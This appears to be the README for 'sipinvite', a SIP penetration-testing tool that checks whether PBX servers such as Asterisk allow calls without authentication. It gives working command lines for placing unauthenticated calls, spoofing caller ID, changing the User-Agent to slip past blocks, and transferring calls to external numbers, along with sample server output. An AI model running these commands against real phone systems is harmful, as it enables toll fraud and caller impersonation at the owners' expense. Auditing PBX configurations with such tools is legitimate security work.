Sipinvite checks if a PBX server allows us to make calls without authentication. If the SIP server has an incorrect configuration, it will allow us to make calls to external numbers. It can also allow us to transfer the call to a second external number.

For example, if your Asterisk server has a bad context configuration, you can accept INVITE request without authorization. In this case, an attacker can make calls without knowing any user/pass.

# Features #
Sipinvite allows us to:
  * Connection via UDP, TCP or TLS protocol.
  * Test remotely if a SIP server requires authentication to make calls.
  * Make calls without auth if the server has a bad configuration.
  * Transfer established calls to a second external number (1).
  * Alter the Callerid if the server allows it.
  * Analyze responses using verbose mode.
  * Allow us to customize the UserAgent.
  * It can use a valid user/pass to make calls with authentication.

(1) If you can send an INVITE through a bad configured server and the call sounds on the target number, it is possible to send a second message (a REFER on this case) to transfer the call to another number:

```
SipINVITE                     SIP Server                      Phone1              Phone2
         ---> INVITE      ---> 
                                        ---> INVITE      --->
                                        <--- 100 Trying  <---
         <--- 100 Trying  <---
                                        <--- 180 Ringing <---
         <--- 180 Ringing <---
                                        <--- 200 Ok      <---
         <--- 200 Ok      <---
         ---> ACK         ---> 
         <--- 200 Ok      <---
         ---> REFER       ---> 
                                        --->           INVITE                --->
         <--- 202 Accept  <---
                                                              <--->  RTP Session <--->
```

# Usage #
```
$ python3 sipinvite.py -h

usage: sipinvite.py [-h] -i IPADDR [-r RPORT] [-p PROTO] [-d DOMAIN] [-cd CONTACT_DOMAIN] [-fn FROM_NAME] [-fu FROM_USER] [-fd FROM_DOMAIN] [-tn TO_NAME] [-tu TO_USER]
                    [-td TO_DOMAIN] [-t TRANSFER_NUMBER] [--user USER] [--pass PWD] [-ua USER_AGENT] [--local-ip LOCALIP] [-th THREADS] [--no-sdp] [-v] [--sdes] [-nocolor]
                    [-o OFILE]

☎️  SIPPTS BY 🅿 🅴 🅿 🅴 🅻 🆄 🆇

█████████████████████████████████████████████████████
█─▄▄▄▄█▄─▄█▄─▄▄─███▄─▄█▄─▀█▄─▄█▄─█─▄█▄─▄█─▄─▄─█▄─▄▄─█
█▄▄▄▄─██─███─▄▄▄████─███─█▄▀─███▄▀▄███─████─████─▄█▀█
▀▄▄▄▄▄▀▄▄▄▀▄▄▄▀▀▀▀▀▄▄▄▀▄▄▄▀▀▄▄▀▀▀▄▀▀▀▄▄▄▀▀▄▄▄▀▀▄▄▄▄▄▀

💾 https://github.com/Pepelux/sippts
🐦 https://twitter.com/pepeluxx

 -= SIP Invite attack =-

options:
  -h, --help                                      show this help message and exit
  -i IPADDR, --ip IPADDR                          Target IP address
  -r RPORT, --remote_port RPORT                   Remote port (default: 5060)
  -p PROTO, --proto PROTO                         Protocol: udp|tcp|tls (default: udp)
  -d DOMAIN, --domain DOMAIN                      SIP Domain or IP address. Ex: my.sipserver.com (default: target IP address)
  -cd CONTACT_DOMAIN, --contact_domain CONTACT_DOMAIN
                                                  Domain or IP address for Contact header. Ex: 10.0.1.2
  -fn FROM_NAME, --from_name FROM_NAME            From Name. Ex: Bob
  -fu FROM_USER, --from-user FROM_USER            Origin numbers to call (From). Ex: 100 | 100,102,105 | 100000000-199999999
  -fd FROM_DOMAIN, --from_domain FROM_DOMAIN      From Domain. Ex: 10.0.0.1
  -tn TO_NAME, --to_name TO_NAME                  To Name. Ex: Alice
  -tu TO_USER, --to-user TO_USER                  Destination numbers to call (To). Ex: 100 | 100,102,105 | 100000000-199999999
  -td TO_DOMAIN, --to_domain TO_DOMAIN            To Domain. Ex: 10.0.0.1
  -t TRANSFER_NUMBER, --transfer TRANSFER_NUMBER  Phone number to transfer the call
  --user USER                                     Authentication user
  --pass PWD                                      Authentication password
  -ua USER_AGENT, --user_agent USER_AGENT         User-Agent header (default: pplsip)
  --local-ip LOCALIP                              Set local IP address (by default try to get it)
  -th THREADS, --threads THREADS                  Number of threads (default: 200)
  --no-sdp                                        Do not send SDP (by default is included)
  -v, --verbose                                   Increase verbosity
  --sdes                                          Use SDES in SDP protocol
  -nocolor                                        Show result without colors
  -o OFILE, --output_file OFILE                   Save data into a log file


Checks if a server allow us to make calls without authentication. If the SIP server has a bad
configuration, it will allow us to make calls to external numbers. Also it can allow us to transfer
the call to a second external number.
```

  * Trying to make a call to the exten 100 (without auth).
```
$ python3 sipinvite.py -i 192.168.0.1 -tu 100
```
  * Trying to make a call to the exten 100 (with auth).
```
$ python3 sipinvite.py -i 192.168.0.1 --user sipuser --pass supersecret -tu 100
```
  * Trying to make a call to the number 555555555 (without auth) with source number 200.
```
$ python3 sipinvite.py -i  192.168.0.1 -fu 200 -tu 555555555 -v
```
  * Trying to make a call to the number 555555555 (without auth) and transfer it to number 444444444.
```
$ python3 sipinvite.py -i 192.168.0.1 -tu 555555555 -t 444444444
```
  * Trying to make a call to the number 555555555 (without auth) using callerid 123456789 and transfer it to number 444444444.
```
$ python3 sipinvite.py -i 192.168.0.1 -tu 555555555 -t 444444444 -fu 123456789
```
  * Maybe 'pplsip' is a known UserAgent and the system automatically blocks the SIP messages. You can change it with a -ua parameter.
```
$ python3 sipinvite.py -i 192.168.0.1 -tu 555555555 -ua myUserAgent
```
  * The call from de Devil };->
```
$ python3 sipinvite.py -i 192.168.0.1 -tu 555555555 -fu 666666666 -fn Devil
```

# Examples #
  * Asterisk server with a well-configured context could allow us to make calls without user authentication:
```
$ python3 sipinvite.py -i  192.168.0.55 -tu 0034666666666
[+] Sending INVITE 100 => 0034666666666
[-] 404 Not Found
```

On the Asterisk console you can see something similar to this:
```
NOTICE[1034]: chan_sip.c:22753 handle_request_invite: Call from '' (X.X.X.X:5070) to extension '0034666666666' rejected because extension not found in context 'default'.
```

  * Asterisk server with a bad-configured context and that also allows us to make calls without user authentication:
```
$ python3 sipinvite.py -i 192.168.0.55 -tu 0034666666666
[+] Sending INVITE 100 => 0034666666666
[-] 100 Trying
[-] 183 Session Progress
[-] 200 OK
```

On the Asterisk console you can see something similar to this:
```
  == Using SIP RTP CoS mark 5
    -- Executing [0034666666666@default:1] Dial("SIP/192.160.0.55-00000001", "SIP/trunk/0034666666666,30") in new stack
  == Using SIP RTP CoS mark 5
    -- Called SIP/trunk/0034666666666
```

Trying a transfer in the same vulnerable server:
```
$ python3 sipinvite.py -i 192.168.0.55 -tu 0034666666666 -t 0034777777777
[+] Sending INVITE 100 => 0034666666666
[-] 100 Trying
[-] 183 Session Progress
[-] 200 OK
[+] Sending ACK
[+] Sending REFER 100 => 0034777777777
[-] 202 Accepted
```

On the Asterisk console you can see something similar to this:
```
  == Using SIP RTP CoS mark 5
    -- Executing [0034666666666@default:1] Dial("SIP/192.168.0.55-00000000", "SIP/trunk/0034666666666,30") in new stack
  == Using SIP RTP CoS mark 5
    -- Called SIP/trunk/0034666666666
    -- SIP/trunk-00000001 is making progress passing it to SIP/192.168.0.55-00000000
    -- SIP/trunk-00000001 answered SIP/192.168.0.55-00000000
    -- Remotely bridging SIP/192.168.0.55-00000000 and SIP/trunk-00000001
    -- Executing [0034777777777@default:1] Dial("SIP/trunk-00000001", "SIP/trunk/0034777777777,30") in new stack
  == Using SIP RTP CoS mark 5
    -- Called SIP/trunk/0034777777777
```